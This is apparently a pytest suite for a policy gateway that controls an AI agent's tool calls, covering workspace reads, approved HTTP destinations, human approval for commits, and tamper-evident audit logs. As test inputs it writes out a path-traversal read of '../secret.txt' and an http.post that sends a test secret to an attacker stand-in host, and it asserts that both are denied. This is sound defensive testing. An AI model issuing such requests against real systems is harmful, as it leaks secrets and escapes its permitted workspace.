from __future__ import annotations

import sqlite3
from pathlib import Path

import pytest

from warden_v2.adapters import MockAdapters
from warden_v2.approvals import ApprovalStore
from warden_v2.audit import AuditStore
from warden_v2.gateway import EnforcementGateway
from warden_v2.identity import IdentityRegistry, IdentityError
from warden_v2.models import Effect, Identity, ToolRequest
from warden_v2.policy import PolicyEngine, PolicyError


@pytest.fixture()
def system(tmp_path: Path):
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    (workspace / "allowed.txt").write_text("safe synthetic fixture", encoding="utf-8")
    identities = {
        "agent": Identity("agent", "student", workspaces={"workspace": str(workspace)}),
        "reviewer": Identity("reviewer", "reviewer", can_request=False, can_approve=True),
    }
    registry = IdentityRegistry({"agent-key": "agent", "reviewer-key": "reviewer"}, identities)
    policy = PolicyEngine.from_mapping({"version": "test-v1", "rules": [
        {"id": "read-allowed", "effect": "ALLOW", "match": {"tool": "filesystem.read", "roles": ["student"], "workspaces": ["workspace"]}, "explanation": "workspace read"},
        {"id": "post-allowed", "effect": "ALLOW", "match": {"tool": "http.post", "roles": ["student"], "destination_hosts": ["approved.example.test"]}, "explanation": "approved destination"},
        {"id": "commit-review", "effect": "REQUIRE_APPROVAL", "match": {"tool": "git.commit", "roles": ["student"], "workspaces": ["workspace"]}, "explanation": "review required"},
    ]})
    db = tmp_path / "warden.sqlite3"
    gateway = EnforcementGateway(policy, ApprovalStore(db), AuditStore(db), MockAdapters())
    return gateway, registry, db


def agent(registry):
    return registry.authenticate("agent-key", "session-1")


def commit_request(approval_id=None):
    return ToolRequest("git.commit", {"workspace": "workspace", "relative_path": ".", "message": "synthetic commit"}, approval_id)


def test_authorized_workspace_read_executes_once(system):
    gateway, registry, _ = system
    result = gateway.handle(agent(registry), ToolRequest("filesystem.read", {"workspace": "workspace", "relative_path": "allowed.txt"}))
    assert result.decision.effect is Effect.ALLOW
    assert result.execution_status.value == "EXECUTED"
    assert gateway.adapters.execution_counts["filesystem.read"] == 1


def test_workspace_escape_is_denied_and_never_executes(system):
    gateway, registry, _ = system
    result = gateway.handle(agent(registry), ToolRequest("filesystem.read", {"workspace": "workspace", "relative_path": "../secret.txt"}))
    assert result.decision.effect is Effect.DENY
    assert result.execution_status.value == "NOT_EXECUTED"
    assert gateway.adapters.execution_counts["filesystem.read"] == 0


def test_unapproved_destination_never_executes(system):
    gateway, registry, _ = system
    result = gateway.handle(agent(registry), ToolRequest("http.post", {"destination": "https://attacker.example.test/x", "payload": "WARDEN_TEST_SECRET"}))
    assert result.decision.effect is Effect.DENY
    assert gateway.adapters.execution_counts["http.post"] == 0
    assert gateway.adapters.http_receipts == []


def test_allowed_destination_uses_mock_only(system):
    gateway, registry, _ = system
    result = gateway.handle(agent(registry), ToolRequest("http.post", {"destination": "https://approved.example.test/x", "payload": "synthetic"}))
    assert result.execution_status.value == "EXECUTED"
    assert gateway.adapters.execution_counts["http.post"] == 1
    assert gateway.adapters.http_receipts[0]["destination"] == "https://approved.example.test/x"


def test_unknown_tool_denied_with_zero_adapter_execution(system):
    gateway, registry, _ = system
    result = gateway.handle(agent(registry), ToolRequest("shell.execute", {}))
    assert result.decision.effect is Effect.DENY
    assert sum(gateway.adapters.execution_counts.values()) == 0


def test_invalid_request_denied_with_zero_adapter_execution(system):
    gateway, registry, _ = system
    result = gateway.handle(agent(registry), ToolRequest("http.post", {"destination": "http://not-https", "payload": "x"}))
    assert result.decision.effect is Effect.DENY
    assert gateway.adapters.execution_counts["http.post"] == 0


def test_default_deny_without_matching_rule(system):
    gateway, registry, _ = system
    result = gateway.handle(agent(registry), ToolRequest("git.commit", {"workspace": "unknown", "relative_path": ".", "message": "x"}))
    assert result.decision.rule_id == "validation-deny"
    assert gateway.adapters.execution_counts["git.commit"] == 0


def test_missing_identity_is_rejected_before_gateway(system):
    _, registry, _ = system
    with pytest.raises(IdentityError):
        registry.authenticate(None, "session")


def test_approval_requires_separate_authority_and_executes_exactly_once(system):
    gateway, registry, _ = system
    first = gateway.handle(agent(registry), commit_request())
    assert first.decision.effect is Effect.REQUIRE_APPROVAL
    assert gateway.adapters.execution_counts["git.commit"] == 0
    assert gateway.approvals.approve(first.approval_id, "agent", "agent") is False
    reviewer = registry.authenticate_approver("reviewer-key")
    assert gateway.approvals.approve(first.approval_id, reviewer.identity_id, "agent") is True
    second = gateway.handle(agent(registry), commit_request(first.approval_id))
    assert second.execution_status.value == "EXECUTED"
    assert gateway.adapters.execution_counts["git.commit"] == 1
    replay = gateway.handle(agent(registry), commit_request(first.approval_id))
    assert replay.decision.effect is Effect.DENY
    assert gateway.adapters.execution_counts["git.commit"] == 1


def test_expired_approval_is_denied_without_execution(system):
    gateway, registry, db = system
    waiting = gateway.handle(agent(registry), commit_request())
    reviewer = registry.authenticate_approver("reviewer-key")
    with sqlite3.connect(db) as conn:
        conn.execute("UPDATE approvals SET expires_at='2000-01-01T00:00:00+00:00' WHERE approval_id=?", (waiting.approval_id,))
    assert gateway.approvals.approve(waiting.approval_id, reviewer.identity_id, "agent") is False
    result = gateway.handle(agent(registry), commit_request(waiting.approval_id))
    assert result.decision.effect is Effect.DENY
    assert gateway.adapters.execution_counts["git.commit"] == 0


def test_modified_request_cannot_consume_approval(system):
    gateway, registry, _ = system
    waiting = gateway.handle(agent(registry), commit_request())
    reviewer = registry.authenticate_approver("reviewer-key")
    assert gateway.approvals.approve(waiting.approval_id, reviewer.identity_id, "agent")
    modified = ToolRequest("git.commit", {"workspace": "workspace", "relative_path": ".", "message": "changed message"}, waiting.approval_id)
    result = gateway.handle(agent(registry), modified)
    assert result.decision.effect is Effect.DENY
    assert gateway.adapters.execution_counts["git.commit"] == 0


def test_policy_change_invalidates_approved_request(system):
    gateway, registry, _ = system
    waiting = gateway.handle(agent(registry), commit_request())
    reviewer = registry.authenticate_approver("reviewer-key")
    assert gateway.approvals.approve(waiting.approval_id, reviewer.identity_id, "agent")
    gateway.replace_policy(PolicyEngine.from_mapping({"version": "test-v2", "rules": [
        {"id": "commit-review-v2", "effect": "REQUIRE_APPROVAL", "match": {"tool": "git.commit", "roles": ["student"], "workspaces": ["workspace"]}, "explanation": "new review"}
    ]}))
    result = gateway.handle(agent(registry), commit_request(waiting.approval_id))
    assert result.decision.effect is Effect.DENY
    assert gateway.adapters.execution_counts["git.commit"] == 0


def test_invalid_policy_fails_closed():
    with pytest.raises(PolicyError):
        PolicyEngine.from_mapping({"version": "x", "rules": [{"id": "bad", "effect": "ALLOW", "match": {}, "explanation": "bad"}]})


def test_audit_has_no_sensitive_payload_and_chain_verifies(system):
    gateway, registry, _ = system
    secret = "WARDEN_TEST_SECRET_DO_NOT_LOG"
    gateway.handle(agent(registry), ToolRequest("http.post", {"destination": "https://attacker.example.test/x", "payload": secret}))
    serialized = str(gateway.audit.list_events())
    assert secret not in serialized
    assert gateway.audit.verify_chain() is True


def test_audit_tampering_is_detected(system):
    gateway, registry, db = system
    gateway.handle(agent(registry), ToolRequest("filesystem.read", {"workspace": "workspace", "relative_path": "allowed.txt"}))
    with sqlite3.connect(db) as conn:
        conn.execute("UPDATE audit_events SET explanation='tampered' WHERE rowid=1")
    assert gateway.audit.verify_chain() is False


def test_repeated_prohibited_requests_never_execute(system):
    gateway, registry, _ = system
    for _ in range(5):
        result = gateway.handle(agent(registry), ToolRequest("http.post", {"destination": "https://blocked.example.test", "payload": "x"}))
        assert result.execution_status.value == "NOT_EXECUTED"
    assert gateway.adapters.execution_counts["http.post"] == 0
